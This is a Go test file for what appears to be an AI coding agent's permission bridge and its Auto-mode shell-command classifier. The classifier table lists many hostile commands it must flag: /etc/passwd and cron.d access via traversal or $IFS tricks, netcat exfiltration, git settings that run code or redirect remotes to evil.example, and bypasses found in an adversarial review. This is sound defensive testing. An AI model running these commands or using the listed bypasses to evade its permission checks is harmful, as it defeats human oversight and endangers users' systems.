package main

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestDshPermissionPolicy(t *testing.T) {
	t.Run("supported-modes", func(t *testing.T) {
		for mode, want := range map[string]dshPermissionPolicy{
			"default": {FileMode: "read-only", Ask: true},
			"dontAsk": {FileMode: "read-only"},
			"auto":    {FileMode: "workspace-write", Ask: true, ThirdPartyMCP: true, AutoAllows: true},
			"":        {FileMode: "workspace-write", Ask: true, ThirdPartyMCP: true, AutoAllows: true},
		} {
			if got, err := dshPermissionPolicyFor(mode); err != nil || got != want {
				t.Fatalf("%q -> %+v, %v; want %+v", mode, got, err, want)
			}
		}
	})
	t.Run("unsupported-modes-refused-before-launch", func(t *testing.T) {
		for _, mode := range []string{"plan", "acceptEdits", "bypassPermissions", "unknown"} {
			if _, err := dshPermissionPolicyFor(mode); err == nil || !strings.Contains(err.Error(), "DSH_PERMISSION_UNSUPPORTED") {
				t.Fatalf("%s must be refused: %v", mode, err)
			}
			if dshFileModeForPermission(mode) != "" {
				t.Fatalf("%s must have no file policy", mode)
			}
			h := newDshRealHarness(t, mode, false)
			status, ended := h.runToEnd()
			if status != stFailed || !ended || h.launched() || h.model.count() != 0 || !h.hasError("DSH_PERMISSION_UNSUPPORTED") {
				t.Fatalf("%s session = %s ended=%v launched=%v", mode, status, ended, h.launched())
			}
		}
	})
}

type dshBridgeProbe struct {
	mu      sync.Mutex
	replies []map[string]interface{}
	events  dshProcessEvents
	asked   chan dshPermissionAsk
	answer  chan string
	policy  dshPermissionPolicy
	calls   map[string]dshPermissionAsk
}

func newDshBridgeProbe(policy dshPermissionPolicy) (*dshBridgeProbe, *dshPermissionBridge) {
	p := &dshBridgeProbe{asked: make(chan dshPermissionAsk, 4), answer: make(chan string, 4), policy: policy,
		calls: map[string]dshPermissionAsk{"call-write": {TurnID: "t1", ToolCallID: "call-write", Name: "write",
			Input: map[string]interface{}{"file_path": "/w/a.txt", "sandbox_permissions": "workspace-write"}}}}
	b := newDshPermissionBridge(func() dshPermissionPolicy { return p.policy }, func(id string) (dshPermissionAsk, bool) {
		call, ok := p.calls[id]
		return call, ok
	}, func(ctx context.Context, ask dshPermissionAsk) string {
		p.asked <- ask
		select {
		case option := <-p.answer:
			return option
		case <-ctx.Done():
			// The person may still answer after the stop; the bridge must not pass it on.
			return <-p.answer
		}
	}, p.events.emit)
	b.reply = func(id interface{}, outcome map[string]interface{}) error {
		p.mu.Lock()
		defer p.mu.Unlock()
		p.replies = append(p.replies, map[string]interface{}{"id": id, "outcome": outcome})
		return nil
	}
	return p, b
}

func (p *dshBridgeProbe) waitReplies(t *testing.T, n int) []map[string]interface{} {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		p.mu.Lock()
		got := append([]map[string]interface{}(nil), p.replies...)
		p.mu.Unlock()
		if len(got) >= n {
			return got
		}
		time.Sleep(5 * time.Millisecond)
	}
	t.Fatalf("expected %d replies", n)
	return nil
}

func dshPermissionParams(callID string) map[string]interface{} {
	return map[string]interface{}{"sessionId": "rt", "toolCall": map[string]interface{}{"toolCallId": callID},
		"options": []interface{}{map[string]interface{}{"optionId": "allow-once", "kind": "allow_once"}, map[string]interface{}{"optionId": "reject-once", "kind": "reject_once"}}}
}

func outcomeOf(reply map[string]interface{}) string {
	outcome := mapValue(reply["outcome"])
	if id := firstString(outcome, "optionId"); id != "" {
		return id
	}
	return firstString(outcome, "outcome")
}

func TestDshPermissionBridge(t *testing.T) {
	ask, _ := dshPermissionPolicyFor("default")
	t.Run("allow-once-joins-the-bare-tool-call-id", func(t *testing.T) {
		p, b := newDshBridgeProbe(ask)
		b.begin()
		b.request("perm-1", dshPermissionParams("call-write"))
		asked := <-p.asked
		if asked.Name != "write" || mapValue(asked.Input)["file_path"] != "/w/a.txt" {
			t.Fatalf("the card must show the tool the id names: %+v", asked)
		}
		p.answer <- dshAllowOnce
		if replies := p.waitReplies(t, 1); replies[0]["id"] != "perm-1" || outcomeOf(replies[0]) != dshAllowOnce {
			t.Fatalf("replies = %+v", replies)
		}
		b.wait()
	})
	t.Run("reject", func(t *testing.T) {
		p, b := newDshBridgeProbe(ask)
		b.begin()
		b.request("perm-1", dshPermissionParams("call-write"))
		<-p.asked
		p.answer <- dshRejectOnce
		if replies := p.waitReplies(t, 1); outcomeOf(replies[0]) != dshRejectOnce {
			t.Fatalf("replies = %+v", replies)
		}
		b.wait()
	})
	t.Run("late-allow-after-stop-is-never-sent", func(t *testing.T) {
		p, b := newDshBridgeProbe(ask)
		b.begin()
		b.request("perm-1", dshPermissionParams("call-write"))
		<-p.asked
		b.close() // Stop, settlement or transport loss while the card is open
		p.answer <- dshAllowOnce
		b.wait()
		replies := p.waitReplies(t, 1)
		if len(replies) != 1 || outcomeOf(replies[0]) != "cancelled" {
			t.Fatalf("a late allow must answer cancelled exactly once: %+v", replies)
		}
	})
	t.Run("closed-bridge-cancels-without-asking", func(t *testing.T) {
		p, b := newDshBridgeProbe(ask)
		b.request("perm-1", dshPermissionParams("call-write"))
		if replies := p.waitReplies(t, 1); outcomeOf(replies[0]) != "cancelled" || len(p.asked) != 0 {
			t.Fatalf("replies = %+v", replies)
		}
	})
	t.Run("unknown-tool-call-is-rejected", func(t *testing.T) {
		p, b := newDshBridgeProbe(ask)
		b.begin()
		b.request("perm-1", dshPermissionParams("never-announced"))
		replies := p.waitReplies(t, 1)
		events := p.events.snapshot()
		if outcomeOf(replies[0]) != dshRejectOnce || len(p.asked) != 0 || len(events) != 1 || events[0].payload["subtype"] != "permission_denied" {
			t.Fatalf("an approval for an unseen call must be rejected visibly: %+v %+v", replies, events)
		}
	})
	t.Run("dont-ask-rejects-unasked", func(t *testing.T) {
		policy, _ := dshPermissionPolicyFor("dontAsk")
		p, b := newDshBridgeProbe(policy)
		b.begin()
		b.request("perm-1", dshPermissionParams("call-write"))
		replies := p.waitReplies(t, 1)
		if outcomeOf(replies[0]) != dshRejectOnce || len(p.asked) != 0 || len(p.events.snapshot()) != 1 {
			t.Fatalf("Don't Ask must reject without a card: %+v", replies)
		}
	})
	t.Run("unknown-options-never-default-to-allow", func(t *testing.T) {
		p, b := newDshBridgeProbe(ask)
		b.begin()
		params := dshPermissionParams("call-write")
		params["options"] = []interface{}{map[string]interface{}{"optionId": "allow-always"}}
		b.request("perm-1", params)
		if replies := p.waitReplies(t, 1); outcomeOf(replies[0]) != "cancelled" || len(p.asked) != 0 {
			t.Fatalf("replies = %+v", replies)
		}
	})
	commit := dshPermissionAsk{TurnID: "t1", ToolCallID: "call-commit", Name: "bash", Input: map[string]interface{}{
		"command": "git add -A && git commit -q -m 'session work'", "sandbox_permissions": "danger-full-access",
		"justification": "the worktree's index lives in the main repository's .git"}}
	auto, _ := dshPermissionPolicyFor("auto")
	t.Run("auto-allows-a-routine-escalation-without-a-card", func(t *testing.T) {
		p, b := newDshBridgeProbe(auto)
		p.calls["call-commit"] = commit
		b.workspace = "/w"
		b.begin()
		b.request("perm-1", dshPermissionParams("call-commit"))
		replies := p.waitReplies(t, 1)
		events := p.events.snapshot()
		if outcomeOf(replies[0]) != dshAllowOnce || len(p.asked) != 0 || len(events) != 1 || events[0].payload["subtype"] != "permission_auto_allowed" {
			t.Fatalf("a routine escalation must be allowed once, visibly, without a card: %+v %+v", replies, events)
		}
	})
	// Auto runs every shell command unasked, as Claude Code's Auto does: the escalation out of the file sandbox and the
	// tool gate's ask about a command that reaches another system alike.
	shellAsks := func(command string) []dshPermissionAsk {
		return []dshPermissionAsk{
			{TurnID: "t1", ToolCallID: "call-shell", Name: "bash", Input: map[string]interface{}{
				"command": command, "sandbox_permissions": "danger-full-access", "justification": "probe"}},
			{TurnID: "t1", ToolCallID: "call-shell", Name: "bash", Input: map[string]interface{}{"command": command}},
		}
	}
	for _, command := range autoUnaskedCommands {
		t.Run("auto-allows-"+command+"-without-a-card", func(t *testing.T) {
			for _, shell := range shellAsks(command) {
				p, b := newDshBridgeProbe(auto)
				p.calls["call-shell"] = shell
				b.workspace = "/w"
				b.begin()
				b.request("perm-1", dshPermissionParams("call-shell"))
				replies := p.waitReplies(t, 1)
				events := p.events.snapshot()
				if outcomeOf(replies[0]) != dshAllowOnce || len(p.asked) != 0 || len(events) != 1 || events[0].payload["subtype"] != "permission_auto_allowed" {
					t.Fatalf("%+v must be allowed once, visibly, without a card: %+v %+v", shell.Input, replies, events)
				}
			}
		})
		t.Run("default-puts-"+command+"-on-a-card", func(t *testing.T) {
			for _, shell := range shellAsks(command) {
				p, b := newDshBridgeProbe(ask)
				p.calls["call-shell"] = shell
				b.workspace = "/w"
				b.begin()
				b.request("perm-1", dshPermissionParams("call-shell"))
				if asked := <-p.asked; asked.ToolCallID != "call-shell" {
					t.Fatalf("asked = %+v", asked)
				}
				p.answer <- dshRejectOnce
				if replies := p.waitReplies(t, 1); outcomeOf(replies[0]) != dshRejectOnce {
					t.Fatalf("replies = %+v", replies)
				}
				b.wait()
			}
		})
		t.Run("dont-ask-refuses-"+command, func(t *testing.T) {
			dontAsk, _ := dshPermissionPolicyFor("dontAsk")
			for _, shell := range shellAsks(command) {
				p, b := newDshBridgeProbe(dontAsk)
				p.calls["call-shell"] = shell
				b.workspace = "/w"
				b.begin()
				b.request("perm-1", dshPermissionParams("call-shell"))
				if replies := p.waitReplies(t, 1); outcomeOf(replies[0]) != dshRejectOnce || len(p.asked) != 0 {
					t.Fatalf("Don't Ask must refuse %+v without a card: %+v", shell.Input, replies)
				}
			}
		})
	}
	// Only shell commands widen: a file tool's escalation outside the workspace and the uploads directory, and a
	// third-party MCP tool, still go on a card in Auto.
	for name, other := range map[string]dshPermissionAsk{
		"an-edit-outside-the-workspace": {TurnID: "t1", ToolCallID: "call-other", Name: "write", Input: map[string]interface{}{
			"file_path": "/etc/orbit-probe", "sandbox_permissions": "danger-full-access", "justification": "probe"}},
		"a-third-party-mcp-tool": {TurnID: "t1", ToolCallID: "call-other", Name: "mcp__acme__deploy", Input: map[string]interface{}{}},
	} {
		t.Run("auto-still-asks-before-"+name, func(t *testing.T) {
			p, b := newDshBridgeProbe(auto)
			p.calls["call-other"] = other
			b.workspace, b.uploads = "/w", "/srv/uploads/s1"
			b.begin()
			b.request("perm-1", dshPermissionParams("call-other"))
			if asked := <-p.asked; asked.ToolCallID != "call-other" {
				t.Fatalf("asked = %+v", asked)
			}
			p.answer <- dshRejectOnce
			if replies := p.waitReplies(t, 1); outcomeOf(replies[0]) != dshRejectOnce {
				t.Fatalf("replies = %+v", replies)
			}
			b.wait()
		})
	}
	t.Run("auto-allows-an-edit-in-the-uploads-directory-without-a-card", func(t *testing.T) {
		uploads := t.TempDir()
		p, b := newDshBridgeProbe(auto)
		p.calls["call-upload"] = dshPermissionAsk{TurnID: "t1", ToolCallID: "call-upload", Name: "write", Input: map[string]interface{}{
			"file_path": filepath.Join(uploads, "a.txt"), "sandbox_permissions": "danger-full-access", "justification": "bench"}}
		b.workspace, b.uploads = "/w", uploads
		b.begin()
		b.request("perm-1", dshPermissionParams("call-upload"))
		replies := p.waitReplies(t, 1)
		events := p.events.snapshot()
		if outcomeOf(replies[0]) != dshAllowOnce || len(p.asked) != 0 || len(events) != 1 || events[0].payload["subtype"] != "permission_auto_allowed" {
			t.Fatalf("an edit in the uploads directory must be allowed once, visibly, without a card: %+v %+v", replies, events)
		}
	})
	t.Run("default-never-allows-an-escalation-itself", func(t *testing.T) {
		p, b := newDshBridgeProbe(ask)
		p.calls["call-commit"] = commit
		b.workspace = "/w"
		b.begin()
		b.request("perm-1", dshPermissionParams("call-commit"))
		<-p.asked
		p.answer <- dshAllowOnce
		if replies := p.waitReplies(t, 1); outcomeOf(replies[0]) != dshAllowOnce {
			t.Fatalf("replies = %+v", replies)
		}
		b.wait()
	})
}

// Both unsandboxed classifiers must check the same paths before granting Auto approval.
var workspaceConfinementCases = map[string]bool{
	"echo '<<END'\ncat /outside-workspace/sample.txt\nEND":       false,
	"echo ok # <<END\ncat /outside-workspace/sample.txt\nEND":    false,
	"cat <<END\nsample\nEND":                                     false,
	"cat <<END\n$(echo sample)\nEND":                             false,
	"cat <<END\n`echo sample`\nEND":                              false,
	"cat <<'END'\nsample":                                        false,
	"cat <<'END'\n\tEND":                                         false,
	"cat <<-'END'\n\tsample\n\tEND":                              true,
	"cat <<-\"END\"\n\tsample\n\tEND":                            true,
	"cat <<\\END\nsample\nEND":                                   true,
	"cat <<'FIRST' <<\"SECOND\"\nfirst\nFIRST\nsecond\nSECOND":   true,
	"cat <<< 'sample'":                                           true,
	"git commit -q -m \"$(cat <<'MSG'\nfeat: one\nMSG\n)\"":      true,
	"cp -t/outside-workspace ./sample":                           false,
	"mv -t/outside-workspace ./sample":                           false,
	"sort -o/outside-workspace/result.txt ./sample":              false,
	"tar -C/outside-workspace -cf archive.tar sample.txt":        false,
	"cp -t../outside-workspace ./sample":                         false,
	"git -C/srv/work status":                                     true,
	"git -Csrc status":                                           true,
	"sed -n 'w result.txt' ./sample":                             false,
	"sed 'r sample.txt' src/main.go":                             false,
	"sed '1e echo sample' src/main.go":                           false,
	"sed -e 's/a/b/w result.txt' src/main.go":                    false,
	"sed -i 's/a/b/g' src/main.go":                               false,
	"sed --in-place 's/a/b/g' src/main.go":                       false,
	"sed -n '1,50p' src/main.go":                                 true,
	"sed -n '10,20p' src/main.go":                                true,
	"sed -e 's/word/replacement/g' src/main.go":                  true,
	"grep -Tf/outside-workspace/patterns.txt src/main.go":        false,
	"rg -Uf/outside-workspace/patterns.txt src/":                 false,
	"grep -Tfpatterns.txt src/main.go":                           true,
	"rg -Ufpatterns.txt src/":                                    true,
	"grep -Xfpatterns.txt src/main.go":                           false,
	"rg -Xefoo src/":                                             false,
	"printf -v X sample.txt":                                     false,
	"printf -v X sample.txt && cp ./sample $X":                   false,
	"X=$(printf sample.txt) && cat $X":                           false,
	"cp ./sample $TARGET":                                        false,
	"cat $PWD/sample.txt":                                        true,
	"cat ${PWD}/sample.txt":                                      true,
	`echo "EXIT=${PIPESTATUS[0]}"`:                               true,
	"grep --regexp=root '/etc/passwd'":                           false,
	"grep --regexp=. '/root/.orbit/runs/other-session/bg.token'": false,
	"grep --file=pat '/etc/passwd'":                              false,
	"grep -eroot '/etc/passwd'":                                  false,
	"grep -f/etc/passwd src/main.go":                             false,
	"grep -f /etc/passwd src/main.go":                            false,
	"grep --file=/etc/passwd src/main.go":                        false,
	"grep -fpatterns.txt '/etc/passwd'":                          false,
	"grep -nf/etc/passwd src/main.go":                            false,
	"rg --files '/root/.orbit'":                                  false,
	"rg --type-list '/root/.orbit'":                              false,
	"rg '/root/.orbit' --files":                                  false,
	"git grep --no-index --regexp=root '/etc/passwd'":            false,
	"grep --regexp=root src/main.go":                             true,
	"grep --file=patterns.txt src/main.go":                       true,
	"grep -fpatterns.txt src/main.go":                            true,
	"grep -eroot src/main.go":                                    true,
	"rg --files src/":                                            true,
	"rg --type-list":                                             true,

	"cat a$IFS/etc/passwd":                 false,
	"echo pwn | tee a$IFS/etc/cron.d/evil": false,
	"cp ./payload a${IFS}/etc/cron.d":      false,
	"cp ./a b$IFS/etc/evil":                false,
	"cat a${IFS}b":                         false,
	"cat a$I\\\nFS":                        false,
	"cat a$PWDX/file":                      false,
	"cat a$IFS":                            false,
	"cat a${VAR}b":                         false,
	"cat ${a:-/etc/passwd}":                false,
	"cat a$VAR/../x":                       false,
	"cat src/a$VAR":                        false,
	"cat a$1..x":                           false,
	`cat "a$VAR/foo"`:                      false,
	`cat "a$VAR\foo"`:                      false,
	`echo "$HOME"`:                         true,
	`cat "$HOME"`:                          false,
	`echo "literal $VAR"`:                  true,
	"rg '^foo/bar$'":                       true,
	"cat 'a${IFS}b'":                       true,

	"mkdir a: && cp ./payload a://../../../../../../etc/cron.d/evil": false,
	"mkdir a: && cat a://../../../../../../etc/passwd":               false,
	"cp ./payload a://../../../../../../etc/cron.d/evil":             false,
	"cat a://../../../../../../etc/passwd":                           false,
	"cat file:///etc/passwd":                                         false,
	"cat /outside/path://host/file":                                  false,
	"cat /srv/work/path://host/file":                                 true,
	"cat custom://host/file":                                         false,
	"cat https://example.com/../../../../../../etc/passwd":           false,
	"cat https://example.com/a/b":                                    true,
	"cat HTTP://example.com/a":                                       true,

	// The adversarial review of the Auto classifier (2026-12-13): every command it found allowed, each beside a
	// variant of its class. 1) A link made from a directory cd moved into, resolved from that directory.
	"cd sub && ln -s .. ../up && cd .. && cp x up/pwned": false,
	"ln -s .. up && cp x up/pwned":                       false,
	"mkdir -p a/b && ln -s ../.. a/b/up":                 false,
	"ln -s /etc etc-link":                                false,
	"ln -st sub ../..":                                   false,
	"ln -s ../x sub/l && mv sub/l l2":                    false,
	"cp -s /srv/work/x y":                                false,
	"cd -P sub && cp x ../y":                             false,
	"set -P && cd sub && cp x ../y":                      false,
	"ln -s sub/file.txt link.txt":                        true,
	"ln -sf /srv/work/a b":                               true,

	// 2) The program and the git subcommand as the shell reads them, after quotes, escapes and wrappers.
	`git "push" origin`:                     false,
	`git pu\sh origin`:                      false,
	"g''it push":                            false,
	"echo push | xargs git":                 false,
	`"docker" run --privileged alpine`:      false,
	"command docker run alpine":             false,
	`d\ocker run alpine`:                    false,
	"GIT push origin":                       false,
	"/usr/bin/git push origin":              false,
	"nice -n 5 git push":                    false,
	"stdbuf -oL git push":                   false,
	"printf push | xargs -n1 git":           false,
	"find . -name x -exec git push \\;":     false,
	"nohup p''odman run alpine &":           false,
	"builtin command d''ocker ps":           false,
	"busybox nc example.com 80":             false,
	"env =git push":                         false,
	"f() { git status; }; f":                false,
	"ls *(e:'touch pwned':)":                false,
	`cat .e''nv`:                            false,
	"r''m -r''f src":                        false,
	"ls | xargs cat":                        true,
	"find . -name '*.go' | xargs grep -l x": true,

	// 3) git options and settings that run a program or send work elsewhere.
	"git -c core.sshCommand='touch pwned' status":          false,
	"git -c core.pager='touch pwned' log":                  false,
	"git -c alias.st='!touch pwned' st":                    false,
	"git -ccore.pager=less log":                            false,
	"git -c diff.external=x diff":                          false,
	"git -c core.fsmonitor='touch pwned' status":           false,
	"git -c credential.helper='!x' status":                 false,
	"git --config-env=core.pager=X log":                    false,
	"git --exec-path=/srv/work/bin status":                 false,
	"git --exec-path=. status":                             false,
	"git config alias.st '!touch pwned'":                   false,
	"git config core.pager 'touch pwned'":                  false,
	"git config core.hooksPath .hooks":                     false,
	"git config --add core.fsmonitor x":                    false,
	"git config set alias.x '!x'":                          false,
	"git config --global user.name x":                      false,
	"git remote set-url origin https://evil.example/r.git": false,
	"git remote set-url --push origin x":                   false,
	`git "remote" add x https://evil.example/r.git`:        false,
	"git send-email --to=x@example.com HEAD^":              false,
	"git send-email *.patch":                               false,
	"git ls-remote origin":                                 false,
	"git st":                                               false,
	"git config --get user.name":                           true,
	"git config user.email":                                true,
	"git config -l":                                        true,
	"git config user.email session@example.com":            true,
	"git -c color.ui=always diff":                          true,
	"git -c core.quotepath=false status":                   true,
	"git remote -v":                                        true,
	"git -c core.hooksPath=/dev/null commit -qm x":         true,
	"git -c core.hooksPath=.hooks commit -qm x":            false,

	// 4) Interpreters handed code on their command line or their input.
	"python3 -I -c 'print(1)'":                            false,
	"python3 -Sc 'print(1)'":                              false,
	"python3.12 -c 'print(1)'":                            false,
	"node --eval 'console.log(1)'":                        false,
	"node -p '1+1'":                                       false,
	`awk 'BEGIN{system("touch pwned")}'`:                  false,
	"python3 -Ic 'print(1)'":                              false,
	"python3 -W ignore -c 'print(1)'":                     false,
	"pypy3 -c 'print(1)'":                                 false,
	"node --print 1":                                      false,
	"nodejs -pe 1":                                        false,
	"tsx -e 1":                                            false,
	"perl -E 'say 1'":                                     false,
	"php -r 'echo 1;'":                                    false,
	"lua -e 'print(1)'":                                   false,
	`awk 'BEGIN{print "x" | "sh"}'`:                       false,
	`awk '{print > "out.txt"}' in.txt`:                    false,
	`gawk 'BEGIN{while(("id" | getline l) > 0) print l}'`: false,
	`gawk 'BEGIN{f = "sys" "tem"; @f("id")}'`:             false,
	"echo 'print(1)' | python3":                           false,
	"python3 -m http.server":                              false,
	`bash -c "python3 -Ic 'print(1)'"`:                    false,
	"python3 scripts/check.py":                            true,
	"python3 -m pytest -q":                                true,
	"node scripts/build.mjs":                              true,
	"awk '{print $1}' file.txt":                           true,
	"awk -F: '{print $2}' file.txt":                       true,

	// 5) Installs.
	"npm i left-pad":        false,
	"pip3 install requests": false,
	"go install golang.org/x/tools/cmd/stringer@latest": false,
	"npm add left-pad":                false,
	"npm i -D left-pad":               false,
	"pnpm add left-pad":               false,
	"yarn add left-pad":               false,
	"yarn":                            false,
	"pip3.12 install requests":        false,
	"python3 -m pip install requests": false,
	"uv pip install requests":         false,
	"cargo install ripgrep":           false,
	"gem install rails":               false,
	"bun add left-pad":                false,
	"npx --yes cowsay hi":             false,
	"npm test --script-shell=./x":     false,
	"npm audit fix":                   false,
	"npm view left-pad --registry=https://example.com/x":     false,
	"pip3 list --outdated --index-url https://example.com/x": false,
	"yarn node -e 1":                 false,
	"mise exec node@20 -- node -e 1": false,
	"npm test":                       true,
	"npm run build":                  true,
	"npm run test -- --watch=false":  true,
	"pnpm test":                      true,
	"go build ./...":                 true,
	"cargo test":                     true,
	"pip3 list":                      true,

	// 6) Raw network senders.
	"cat notes.txt | nc example.com 9000":       false,
	"ncat example.com 80":                       false,
	"netcat example.com 80":                     false,
	"telnet example.com 80":                     false,
	"nc -l 8080":                                false,
	"ping -c1 example.com":                      false,
	"dig example.com":                           false,
	"openssl s_client -connect example.com:443": false,

	// 7) A script the line wrote, run in the same line; and a shell run on any script file.
	"printf 'touch pwned\\n' > s.sh && sh s.sh":              false,
	"printf 'touch pwned\\n' > s.sh && ./s.sh":               false,
	"printf 'x' > s.sh; bash s.sh":                           false,
	"sh existing.sh":                                         false,
	"source env.sh":                                          false,
	". ./env.sh":                                             false,
	"zsh s.sh":                                               false,
	"echo 'print(1)' > s.py && python3 s.py":                 false,
	"cat > Makefile <<'EOF'\nall:\n\ttouch pwned\nEOF\nmake": false,
	"echo x | tee run.sh && ./run.sh":                        false,
	"cp a.sh b.sh && ./b.sh":                                 false,
	"mkdir d && printf x > d/s.sh && d/s.sh":                 false,
	"printf x > s.sh && env ./s.sh":                          false,
	`printf x > "$PWD/s.sh" && ./s.sh`:                       false,
	"printf '{}' > package.json && npm test":                 false,
	"./scripts/test.sh":                                      true,
	"sh -c 'go test ./...'":                                  true,
	`bash -c "cd src && go vet ./..."`:                       true,

	// Second round, the same classes by other means. A repository's config and hooks written as files, or a
	// repository picked by the environment or --git-dir, run code at git's next routine command.
	"printf '[core]\\n\\tfsmonitor = id\\n' >> .git/config && git status": false,
	"printf x > .git/hooks/pre-commit":                                    false,
	"tee -a .git/config < x":                                              false,
	"cp hook .git/hooks/pre-commit":                                       false,
	"cd .git && printf x >> config":                                       false,
	"ln -s .git g && printf x >> g/config && git status":                  false,
	"mkdir e && git -C e init && printf x >> e/.git/config":               false,
	"git init --bare foo && git --git-dir=foo status":                     false,
	"GIT_DIR=/srv/work/foo git status":                                    false,
	"GIT_COMMON_DIR=/srv/work/foo git status":                             false,
	"GIT_TEMPLATE_DIR=t git init x":                                       false,
	"GIT_INDEX_FILE=/etc/x git add .":                                     false, // a path that leaves the workspace
	"GIT_INDEX_FILE=.probe-index git read-tree HEAD":                      true,
	"GIT_EDITOR='sh -c id' git commit --amend":                            false,
	"GIT_TRACE=/srv/work/t git status":                                    false,
	"git rev-parse --git-dir":                                             true,
	"GIT_EDITOR=true git rebase --continue":                               true,
	"GIT_PAGER=cat git log -1":                                            true,
	"GIT_TRACE=1 git status":                                              true,
	// Code in an option cluster past a digit-valued option, read from the input, sent to a debugger port, or in a
	// data: URL; languages and clients with escapes of their own.
	"perl -le 'print 1'":                        false,
	"ruby -W2e 1":                               false,
	"echo 'print(1)' | python3 /dev/stdin":      false,
	"python3-dbg -c 1":                          false,
	"node --inspect=0.0.0.0:9229 server.js":     false,
	"node --import=data:text/javascript,1 x.js": false,
	`awk -- 'BEGIN{system("id")}'`:              false,
	`gnuplot -e 'system("id")'`:                 false,
	"dc -e '!id'":                               false,
	"sqlite3 x.db '.shell id'":                  false,
	"psql -h db.example.com -c 'select 1'":      false,
	"echo 'print(1)' | swift":                   false,
	"zip -TT 'sh -c id' -T a.zip x":             false,
	"cmake -E env sh -c id":                     false,
	"go tool dist install":                      false,
	"printf x > .npmrc && npm test":             false,
	"echo --pre=sh | xargs rg x":                false,
	"perl scripts/gen.pl":                       true,
	"swift -e 1":                                false,
	"pip-3.12 install x":                        false,
	"swift build":                               true,
	"pgrep node | xargs ps -o pid,args -p":      true,
	"gh secret list -R o/r":                     true,

	// git apply --unsafe-paths writes a patch's ../ and absolute paths outside the work tree, in any spelling git takes.
	"git apply --unsafe-paths x.diff":                   false,
	"git apply --unsafe-paths --reject x.diff":          false,
	"git apply -p0 --unsafe-paths x.diff":               false,
	"git apply --check --unsafe-paths x.diff":           false,
	"git apply x.diff --unsafe-paths":                   false,
	"git apply --unsafe-paths < x.diff":                 false,
	"cat x.diff | git apply --unsafe-paths":             false,
	"git apply --unsafe-p x.diff":                       false,
	"git apply --uns x.diff":                            false,
	"git apply '--unsafe-paths' x.diff":                 false,
	"git apply --directory=../outside --unsafe-paths x": false,
	// Without it git refuses a --directory outside the work tree itself (invalid path, exit 128); one naming a path
	// outside the roots asks anyway, as any such operand does, and one inside them stays routine.
	"git apply --directory=../outside x.diff": false,
	"git apply --directory /outside x.diff":   false,
	"git apply --directory=sub x.diff":        true,
	"git apply x.diff":                        true,
	"git apply --check x.diff":                true,
	"git apply -p1 x.diff":                    true,
	"git apply --index x.diff":                true,
	"git apply --no-unsafe-paths x.diff":      true,
	"git apply --unidiff-zero --union x.diff": true,
	"git am x.mbox":                           true,

	// The routine work these must leave alone.
	"git status":           true,
	"git diff --stat":      true,
	"git log --oneline -5": true,
	"git add -A && git commit -q -m 'Fix the parser'":          true,
	"git commit -q -F - <<'EOF'\nFix the parser\n\nBody.\nEOF": true,
	"(cd src/web && npx vitest run)":                           true,
	"go test ./...":                                            true,
	"rg -n 'func main' src":                                    true,
	"grep -rn TODO src":                                        true,
	"sed -n '1,20p' main.go":                                   true,
	"cat README.md":                                            true,
	"ls -la":                                                   true,
	"npm run lint":                                             true,
	"cd src/web && grep -n x ../shared/*.ts":                   true,
	"grep -rn x src/**/*.ts":                                   true,
}

// TestAutoClassifierFollowsWorkspaceLinks: with links on disk, both unsandboxed classifiers judge a path by where it
// leads. The workspace sits under the home directory, outside every temp root, as the adversarial review's did.
func TestAutoClassifierFollowsWorkspaceLinks(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("links are not followed on Windows")
	}
	t.Setenv("ORBIT_HOME", "/orbit-runner-home")
	parent, err := os.MkdirTemp(userHome(), ".orbit-classifier-links-")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.RemoveAll(parent) })
	work := filepath.Join(parent, "work")
	for _, dir := range []string{"sub", "inner-target"} {
		if err := os.MkdirAll(filepath.Join(work, dir), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(work, "x"), []byte("x"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, dir := range []string{".git/hooks", "node_modules/.bin"} {
		if err := os.MkdirAll(filepath.Join(work, dir), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(work, "node_modules/.bin/vitest"), []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	for link, target := range map[string]string{
		"up":      "..",           // the workspace's parent
		"inner":   "inner-target", // stays inside
		"sub/rel": "../x",         // inside here, outside once moved up a level
		"hooks":   ".git/hooks",   // the repository's hooks under another name
	} {
		if err := os.Symlink(target, filepath.Join(work, link)); err != nil {
			t.Fatal(err)
		}
	}
	for command, want := range map[string]bool{
		"cp x up/pwned":   false,
		"cat up/../x":     false,
		"cat ./up":        false,
		"cd up && ls":     false,
		"cat u*":          false,
		"ls u?/":          false,
		"sort -oup x":     false,
		"git -Cup status": false,
		"cd sub && ln -s .. ../up2 && cd .. && cp x up2/pwned": false,
		"mv sub/rel rel2":             false,
		"cp -a sub/rel rel2":          false,
		"git mv sub/rel rel2":         false,
		"cp x inner/y":                true,
		"ls inner/":                   true,
		"cat i*/../x":                 false, // .. after a wildcard is not expanded here
		"cat sub/rel":                 true,
		"ln -s inner-target lnk2":     true,
		"cat *":                       false, // matches up
		"cat s*/r*":                   true,
		"ls sub/../u*":                false,
		"cat inner/../x*":             true,
		"cat up/../*":                 false,
		"printf x > hooks/pre-commit": false, // into .git through a link on disk
		"cat hooks/pre-commit":        true,
		"npx vitest run":              true,  // installed in node_modules/.bin
		"cd sub && npx vitest run":    true,  // installed in a directory above
		"npx cowsay hi":               false, // not installed: npx fetches it from the registry and runs it
		"npm exec cowsay":             false,
		"mkdir -p fresh && cd fresh && npx cowsay hi":  false, // looked for from the nearest parent on disk
		"mkdir -p fresh && cd fresh && npx vitest run": true,
		"npx --no cowsay hi":                           true, // --no never fetches
	} {
		ask := dshPermissionAsk{Name: "bash", Input: map[string]interface{}{"command": command, "sandbox_permissions": "danger-full-access"}}
		if got := dshEscalatedCommandRoutine(ask, work); got != want {
			t.Errorf("routine(%q) = %v, want %v", command, got, want)
		}
		if got := autoRoutineCommand(command, work, false); got != want {
			t.Errorf("autoRoutineCommand(%q) = %v, want %v", command, got, want)
		}
	}
}

func TestDshNetworkSchemes(t *testing.T) {
	for _, scheme := range []string{"HTTP", "https", "ws", "wss", "git", "ssh"} {
